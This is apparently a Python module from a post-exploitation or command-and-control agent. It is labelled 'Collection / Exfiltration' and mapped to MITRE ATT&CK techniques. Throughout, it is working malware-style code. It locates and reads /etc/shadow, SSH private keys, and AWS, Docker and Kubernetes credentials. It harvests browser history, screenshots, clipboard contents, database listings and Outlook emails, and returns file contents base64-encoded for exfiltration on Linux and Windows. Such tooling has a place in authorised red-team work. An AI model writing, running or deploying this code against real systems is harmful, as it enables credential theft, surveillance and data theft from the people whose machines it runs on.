#!/usr/bin/env python3
"""
Module: Collection / Exfiltration
MITRE: T1005 (Data from Local System), T1020 (Automated Exfiltration), T1041 (Exfiltration Over C2 Channel)
"""
import os
import platform
import subprocess
import json
import base64
import tarfile
import tempfile
import shutil
from typing import Dict, Any, List

from agent_base import Module, ModuleResult


class CollectionModule(Module):
    name = "collect"
    description = "Data collection and exfiltration: files, screenshots, clipboard, databases, email"
    mitre_techniques = ["T1005", "T1020", "T1041", "T1115", "T1119", "T1560"]
    requires_admin = False
    platform = ["linux", "windows"]

    async def run(self, agent, params: Dict[str, Any] = None) -> ModuleResult:
        params = params or {}
        action = params.get("action", "enum")
        target_path = params.get("path", "")
        pattern = params.get("pattern", "*")
        max_size = params.get("max_size", 100 * 1024 * 1024)  # 100MB default

        results = {}

        try:
            if platform.system().lower() == "linux":
                if action == "enum":
                    results = await self._enum_collection_targets()
                elif action == "files":
                    results = await self._collect_files(target_path, pattern, max_size)
                elif action == "archive":
                    results = await self._create_archive(target_path, pattern, max_size)
                elif action == "screenshot":
                    results = await self._take_screenshot()
                elif action == "clipboard":
                    results = await self._get_clipboard()
                elif action == "browser":
                    results = await self._collect_browser_data()
                elif action == "database":
                    results = await self._collect_databases()
                else:
                    results = {"error": f"Unknown action: {action}"}

            elif platform.system().lower() == "windows":
                if action == "enum":
                    results = await self._enum_collection_targets_windows()
                elif action == "files":
                    results = await self._collect_files_windows(target_path, pattern, max_size)
                elif action == "archive":
                    results = await self._create_archive_windows(target_path, pattern, max_size)
                elif action == "screenshot":
                    results = await self._take_screenshot_windows()
                elif action == "clipboard":
                    results = await self._get_clipboard_windows()
                elif action == "browser":
                    results = await self._collect_browser_data_windows()
                elif action == "email":
                    results = await self._collect_email_windows()
                else:
                    results = {"error": f"Unknown action: {action}"}

            return ModuleResult(
                module=self.name,
                success=True,
                output=results,
                mitre_techniques=self.mitre_techniques
            )

        except Exception as e:
            return ModuleResult(
                module=self.name,
                success=False,
                error=str(e)
            )

    # ==================== LINUX ====================

    async def _enum_collection_targets(self) -> Dict[str, Any]:
        """Enumerate interesting files and locations for collection."""
        results = {
            "config_files": [],
            "databases": [],
            "ssh_keys": [],
            "browser_profiles": [],
            "git_repos": [],
            "aws_creds": [],
            "docker_configs": [],
            "kubeconfigs": [],
        }

        # Config files
        config_patterns = [
            "/etc/passwd", "/etc/shadow", "/etc/sudoers",
            "/etc/ssh/sshd_config", "/etc/nginx/nginx.conf",
            "/etc/apache2/apache2.conf", "/etc/httpd/conf/httpd.conf",
            "/var/www/**/config*.php", "/var/www/**/.env*",
            "/opt/**/config*.yaml", "/opt/**/config*.yml",
            "/home/*/.env*", "/root/.env*",
        ]
        import glob
        for pattern in config_patterns:
            for f in glob.glob(pattern, recursive=True):
                if os.path.isfile(f) and os.path.getsize(f) < 1024*1024:
                    results["config_files"].append(f)

        # Databases
        db_patterns = [
            "/var/lib/mysql/*.ibd", "/var/lib/mysql/*.frm",
            "/var/lib/postgresql/*/main/*.dat",
            "/var/lib/mongodb/*.wt",
            "/var/lib/redis/dump.rdb",
            "/etc/mysql/my.cnf", "/etc/postgresql/*/main/postgresql.conf",
        ]
        for pattern in db_patterns:
            for f in glob.glob(pattern, recursive=True):
                if os.path.isfile(f):
                    results["databases"].append(f)

        # SSH keys
        for key_file in glob.glob("/home/*/.ssh/id_*", recursive=True):
            if not key_file.endswith(".pub"):
                results["ssh_keys"].append(key_file)
        for key_file in glob.glob("/root/.ssh/id_*"):
            if not key_file.endswith(".pub"):
                results["ssh_keys"].append(key_file)

        # Browser profiles
        browsers = {
            "firefox": "/home/*/.mozilla/firefox/*/places.sqlite",
            "chrome": "/home/*/.config/google-chrome/*/History",
            "chromium": "/home/*/.config/chromium/*/History",
        }
        for browser, pattern in browsers.items():
            for f in glob.glob(pattern):
                if os.path.isfile(f):
                    results["browser_profiles"].append({"browser": browser, "file": f})

        # Git repos
        for git_dir in glob.glob("/home/*/.git", recursive=True):
            results["git_repos"].append(git_dir.replace("/.git", ""))
        for git_dir in glob.glob("/opt/*/.git", recursive=True):
            results["git_repos"].append(git_dir.replace("/.git", ""))

        # AWS credentials
        for f in glob.glob("/home/*/.aws/credentials", recursive=True):
            results["aws_creds"].append(f)
        for f in glob.glob("/root/.aws/credentials"):
            results["aws_creds"].append(f)

        # Docker configs
        for f in glob.glob("/home/*/.docker/config.json", recursive=True):
            results["docker_configs"].append(f)
        for f in glob.glob("/root/.docker/config.json"):
            results["docker_configs"].append(f)

        # Kubernetes configs
        for f in glob.glob("/home/*/.kube/config", recursive=True):
            results["kubeconfigs"].append(f)
        for f in glob.glob("/root/.kube/config"):
            results["kubeconfigs"].append(f)

        return results

    async def _collect_files(self, target_path: str, pattern: str, max_size: int) -> Dict[str, Any]:
        """Collect files matching pattern."""
        results = {"files": [], "total_size": 0, "truncated": False}

        if not target_path:
            return {"error": "No target path specified"}

        import glob
        search_pattern = os.path.join(target_path, "**", pattern)
        for filepath in glob.glob(search_pattern, recursive=True):
            if os.path.isfile(filepath):
                size = os.path.getsize(filepath)
                if results["total_size"] + size > max_size:
                    results["truncated"] = True
                    break
                try:
                    with open(filepath, "rb") as f:
                        content = f.read()
                    results["files"].append({
                        "path": filepath,
                        "size": size,
                        "content_b64": base64.b64encode(content).decode(),
                    })
                    results["total_size"] += size
                except Exception as e:
                    results["files"].append({"path": filepath, "error": str(e)})

        return results

    async def _create_archive(self, target_path: str, pattern: str, max_size: int) -> Dict[str, Any]:
        """Create tar.gz archive of collected files."""
        results = {"archive_path": "", "size": 0, "files": 0}

        if not target_path:
            return {"error": "No target path specified"}

        import glob
        search_pattern = os.path.join(target_path, "**", pattern)
        files = [f for f in glob.glob(search_pattern, recursive=True) if os.path.isfile(f)]

        if not files:
            return {"error": "No files found"}

        with tempfile.NamedTemporaryFile(suffix=".tar.gz", delete=False) as tmp:
            archive_path = tmp.name

        try:
            with tarfile.open(archive_path, "w:gz") as tar:
                for filepath in files:
                    if os.path.getsize(filepath) > max_size:
                        continue
                    tar.add(filepath, arcname=os.path.relpath(filepath, target_path))
                    results["files"] += 1

            results["archive_path"] = archive_path
            results["size"] = os.path.getsize(archive_path)
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _take_screenshot(self) -> Dict[str, Any]:
        """Take screenshot (requires X11/Wayland)."""
        results = {"screenshot_path": "", "success": False}

        try:
            # Try various screenshot tools
            tools = [
                ["import", "-window", "root", "/tmp/screenshot.png"],  # ImageMagick
                ["gnome-screenshot", "-f", "/tmp/screenshot.png"],
                ["scrot", "/tmp/screenshot.png"],
                ["maim", "/tmp/screenshot.png"],
            ]
            for cmd in tools:
                try:
                    subprocess.run(cmd, check=True, timeout=10)
                    if os.path.exists("/tmp/screenshot.png"):
                        with open("/tmp/screenshot.png", "rb") as f:
                            results["content_b64"] = base64.b64encode(f.read()).decode()
                        results["screenshot_path"] = "/tmp/screenshot.png"
                        results["success"] = True
                        break
                except Exception:
                    continue
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _get_clipboard(self) -> Dict[str, Any]:
        """Get clipboard content."""
        results = {"content": "", "success": False}

        try:
            tools = [
                ["xclip", "-o", "-selection", "clipboard"],
                ["xsel", "-b"],
                ["wl-paste"],
            ]
            for cmd in tools:
                try:
                    output = subprocess.check_output(cmd, stderr=subprocess.DEVNULL, text=True, timeout=5)
                    results["content"] = output
                    results["success"] = True
                    break
                except Exception:
                    continue
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _collect_browser_data(self) -> Dict[str, Any]:
        """Collect browser history, cookies, logins."""
        results = {"firefox": [], "chrome": [], "chromium": []}

        import sqlite3
        import glob

        # Firefox
        for profile in glob.glob("/home/*/.mozilla/firefox/*/places.sqlite"):
            try:
                conn = sqlite3.connect(f"file:{profile}?mode=ro", uri=True)
                cursor = conn.cursor()
                cursor.execute("SELECT url, title, visit_count, last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 100")
                for row in cursor.fetchall():
                    results["firefox"].append({"url": row[0], "title": row[1], "visits": row[2], "last_visit": row[3]})
                conn.close()
            except Exception:
                pass

        # Chrome/Chromium
        for browser, path in [("chrome", "/home/*/.config/google-chrome/*/History"), ("chromium", "/home/*/.config/chromium/*/History")]:
            for db in glob.glob(path):
                try:
                    # Copy to avoid lock
                    import shutil
                    tmp_db = f"/tmp/{browser}_history_{os.getpid()}.db"
                    shutil.copy2(db, tmp_db)
                    conn = sqlite3.connect(tmp_db)
                    cursor = conn.cursor()
                    cursor.execute("SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 100")
                    for row in cursor.fetchall():
                        results[browser].append({"url": row[0], "title": row[1], "visits": row[2], "last_visit": row[3]})
                    conn.close()
                    os.unlink(tmp_db)
                except Exception:
                    pass

        return results

    async def _collect_databases(self) -> Dict[str, Any]:
        """Enumerate and dump accessible databases."""
        results = {"databases": []}

        # MySQL
        try:
            output = subprocess.check_output(["mysql", "-e", "SHOW DATABASES"], stderr=subprocess.DEVNULL, text=True)
            results["databases"].append({"type": "mysql", "databases": output.strip().split('\n')[1:]})
        except Exception:
            pass

        # PostgreSQL
        try:
            output = subprocess.check_output(["psql", "-c", "\\l"], stderr=subprocess.DEVNULL, text=True)
            results["databases"].append({"type": "postgresql", "output": output})
        except Exception:
            pass

        # SQLite files
        import glob
        for db_file in glob.glob("/var/**/*.db", recursive=True) + glob.glob("/home/*/*.db", recursive=True):
            if os.path.isfile(db_file) and os.path.getsize(db_file) < 50*1024*1024:
                results["databases"].append({"type": "sqlite", "file": db_file, "size": os.path.getsize(db_file)})

        return results

    # ==================== WINDOWS ====================

    async def _enum_collection_targets_windows(self) -> Dict[str, Any]:
        """Enumerate collection targets on Windows."""
        results = {
            "user_files": [],
            "databases": [],
            "browser_profiles": [],
            "registry_keys": [],
            "outlook_pst": [],
            "rdp_files": [],
            "putty_sessions": [],
        }

        # User files of interest
        user_profile = os.environ.get("USERPROFILE", "")
        interesting_exts = [".doc", ".docx", ".xls", ".xlsx", ".pdf", ".txt", ".rtf", ".pst", ".ost", ".msg", ".eml"]
        for root, dirs, files in os.walk(user_profile):
            for f in files:
                if any(f.lower().endswith(ext) for ext in interesting_exts):
                    full = os.path.join(root, f)
                    try:
                        if os.path.getsize(full) < 50*1024*1024:
                            results["user_files"].append(full)
                    except Exception:
                        pass
            if len(results["user_files"]) > 500:
                break

        # Browser profiles
        browsers = {
            "chrome": os.path.join(os.environ.get("LOCALAPPDATA", ""), r"Google\Chrome\User Data"),
            "edge": os.path.join(os.environ.get("LOCALAPPDATA", ""), r"Microsoft\Edge\User Data"),
            "firefox": os.path.join(os.environ.get("APPDATA", ""), r"Mozilla\Firefox\Profiles"),
        }
        for browser, path in browsers.items():
            if os.path.exists(path):
                results["browser_profiles"].append({"browser": browser, "path": path})

        # Registry keys
        import winreg
        reg_keys = [
            (winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU"),
            (winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths"),
            (winreg.HKEY_CURRENT_USER, r"Software\SimonTatham\PuTTY\Sessions"),
        ]
        for hkey, path in reg_keys:
            try:
                key = winreg.OpenKey(hkey, path)
                i = 0
                while True:
                    try:
                        name, value, _ = winreg.EnumValue(key, i)
                        results["registry_keys"].append({"path": path, "name": name, "value": value})
                        i += 1
                    except OSError:
                        break
            except Exception:
                pass

        # Outlook PST
        for root, dirs, files in os.walk(user_profile):
            for f in files:
                if f.lower().endswith(".pst") or f.lower().endswith(".ost"):
                    results["outlook_pst"].append(os.path.join(root, f))

        # RDP files
        for f in glob.glob(os.path.join(user_profile, "**", "*.rdp"), recursive=True):
            results["rdp_files"].append(f)

        # PuTTY sessions
        try:
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\SimonTatham\PuTTY\Sessions")
            i = 0
            while True:
                try:
                    name = winreg.EnumKey(key, i)
                    results["putty_sessions"].append(name)
                    i += 1
                except OSError:
                    break
        except Exception:
            pass

        return results

    async def _collect_files_windows(self, target_path: str, pattern: str, max_size: int) -> Dict[str, Any]:
        """Collect files on Windows."""
        results = {"files": [], "total_size": 0, "truncated": False}

        if not target_path:
            return {"error": "No target path specified"}

        import glob
        search_pattern = os.path.join(target_path, "**", pattern)
        for filepath in glob.glob(search_pattern, recursive=True):
            if os.path.isfile(filepath):
                size = os.path.getsize(filepath)
                if results["total_size"] + size > max_size:
                    results["truncated"] = True
                    break
                try:
                    with open(filepath, "rb") as f:
                        content = f.read()
                    results["files"].append({
                        "path": filepath,
                        "size": size,
                        "content_b64": base64.b64encode(content).decode(),
                    })
                    results["total_size"] += size
                except Exception as e:
                    results["files"].append({"path": filepath, "error": str(e)})

        return results

    async def _create_archive_windows(self, target_path: str, pattern: str, max_size: int) -> Dict[str, Any]:
        """Create ZIP archive on Windows."""
        results = {"archive_path": "", "size": 0, "files": 0}

        if not target_path:
            return {"error": "No target path specified"}

        import glob
        search_pattern = os.path.join(target_path, "**", pattern)
        files = [f for f in glob.glob(search_pattern, recursive=True) if os.path.isfile(f)]

        if not files:
            return {"error": "No files found"}

        import zipfile
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            archive_path = tmp.name

        try:
            with zipfile.ZipFile(archive_path, "w", zipfile.ZIP_DEFLATED) as zf:
                for filepath in files:
                    if os.path.getsize(filepath) > max_size:
                        continue
                    zf.write(filepath, os.path.relpath(filepath, target_path))
                    results["files"] += 1

            results["archive_path"] = archive_path
            results["size"] = os.path.getsize(archive_path)
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _take_screenshot_windows(self) -> Dict[str, Any]:
        """Take screenshot on Windows."""
        results = {"screenshot_path": "", "success": False}

        try:
            import win32gui
            import win32ui
            import win32con
            import win32api

            # Get screen dimensions
            width = win32api.GetSystemMetrics(win32con.SM_CXVIRTUALSCREEN)
            height = win32api.GetSystemMetrics(win32con.SM_CYVIRTUALSCREEN)
            left = win32api.GetSystemMetrics(win32con.SM_XVIRTUALSCREEN)
            top = win32api.GetSystemMetrics(win32con.SM_YVIRTUALSCREEN)

            # Create DC
            hdesktop = win32gui.GetDesktopWindow()
            hdc = win32gui.GetWindowDC(hdesktop)
            memdc = win32ui.CreateDCFromHandle(hdc)
            save_dc = memdc.CreateCompatibleDC()

            # Create bitmap
            bmp = win32ui.CreateBitmap()
            bmp.CreateCompatibleBitmap(memdc, width, height)
            save_dc.SelectObject(bmp)

            # Copy screen
            save_dc.BitBlt((0, 0), (width, height), memdc, (left, top), win32con.SRCCOPY)

            # Save to file
            screenshot_path = os.path.join(tempfile.gettempdir(), "screenshot.bmp")
            bmp.SaveBitmapFile(save_dc, screenshot_path)

            # Convert to base64
            with open(screenshot_path, "rb") as f:
                results["content_b64"] = base64.b64encode(f.read()).decode()
            results["screenshot_path"] = screenshot_path
            results["success"] = True

            # Cleanup
            win32gui.DeleteObject(bmp.GetHandle())
            save_dc.DeleteDC()
            memdc.DeleteDC()
            win32gui.ReleaseDC(hdesktop, hdc)

        except Exception as e:
            results["error"] = str(e)

        return results

    async def _get_clipboard_windows(self) -> Dict[str, Any]:
        """Get clipboard content on Windows."""
        results = {"content": "", "success": False}

        try:
            import win32clipboard
            win32clipboard.OpenClipboard()
            if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_UNICODETEXT):
                results["content"] = win32clipboard.GetClipboardData(win32clipboard.CF_UNICODETEXT)
            elif win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_TEXT):
                results["content"] = win32clipboard.GetClipboardData(win32clipboard.CF_TEXT)
            win32clipboard.CloseClipboard()
            results["success"] = True
        except Exception as e:
            results["error"] = str(e)

        return results

    async def _collect_browser_data_windows(self) -> Dict[str, Any]:
        """Collect browser data on Windows."""
        results = {"chrome": [], "edge": [], "firefox": []}

        import sqlite3
        import glob
        import shutil

        # Chrome/Edge
        for browser, path_pattern in [
            ("chrome", os.path.join(os.environ.get("LOCALAPPDATA", ""), r"Google\Chrome\User Data\*\History")),
            ("edge", os.path.join(os.environ.get("LOCALAPPDATA", ""), r"Microsoft\Edge\User Data\*\History")),
        ]:
            for db in glob.glob(path_pattern):
                try:
                    tmp_db = f"/tmp/{browser}_history_{os.getpid()}.db"
                    shutil.copy2(db, tmp_db)
                    conn = sqlite3.connect(tmp_db)
                    cursor = conn.cursor()
                    cursor.execute("SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 100")
                    for row in cursor.fetchall():
                        results[browser].append({"url": row[0], "title": row[1], "visits": row[2], "last_visit": row[3]})
                    conn.close()
                    os.unlink(tmp_db)
                except Exception:
                    pass

        # Firefox
        for db in glob.glob(os.path.join(os.environ.get("APPDATA", ""), r"Mozilla\Firefox\Profiles\*\places.sqlite")):
            try:
                conn = sqlite3.connect(f"file:{db}?mode=ro", uri=True)
                cursor = conn.cursor()
                cursor.execute("SELECT url, title, visit_count, last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 100")
                for row in cursor.fetchall():
                    results["firefox"].append({"url": row[0], "title": row[1], "visits": row[2], "last_visit": row[3]})
                conn.close()
            except Exception:
                pass

        return results

    async def _collect_email_windows(self) -> Dict[str, Any]:
        """Collect Outlook email data."""
        results = {"accounts": [], "folders": [], "emails": []}

        try:
            import win32com.client
            outlook = win32com.client.Dispatch("Outlook.Application").GetNamespace("MAPI")

            # Accounts
            for account in outlook.Accounts:
                results["accounts"].append({
                    "name": account.DisplayName,
                    "email": account.SmtpAddress,
                    "type": account.AccountType,
                })

            # Folders
            for folder in outlook.Folders:
                results["folders"].append({"name": folder.Name, "items": folder.Items.Count})
                # Get recent emails
                messages = folder.Items
                messages.Sort("[ReceivedTime]", True)
                for i, msg in enumerate(messages):
                    if i >= 50:
                        break
                    results["emails"].append({
                        "subject": msg.Subject,
                        "sender": msg.SenderEmailAddress,
                        "received": str(msg.ReceivedTime),
                        "folder": folder.Name,
                    })

        except Exception as e:
            results["error"] = str(e)

        return results


# Export for auto-loading
module = CollectionModule()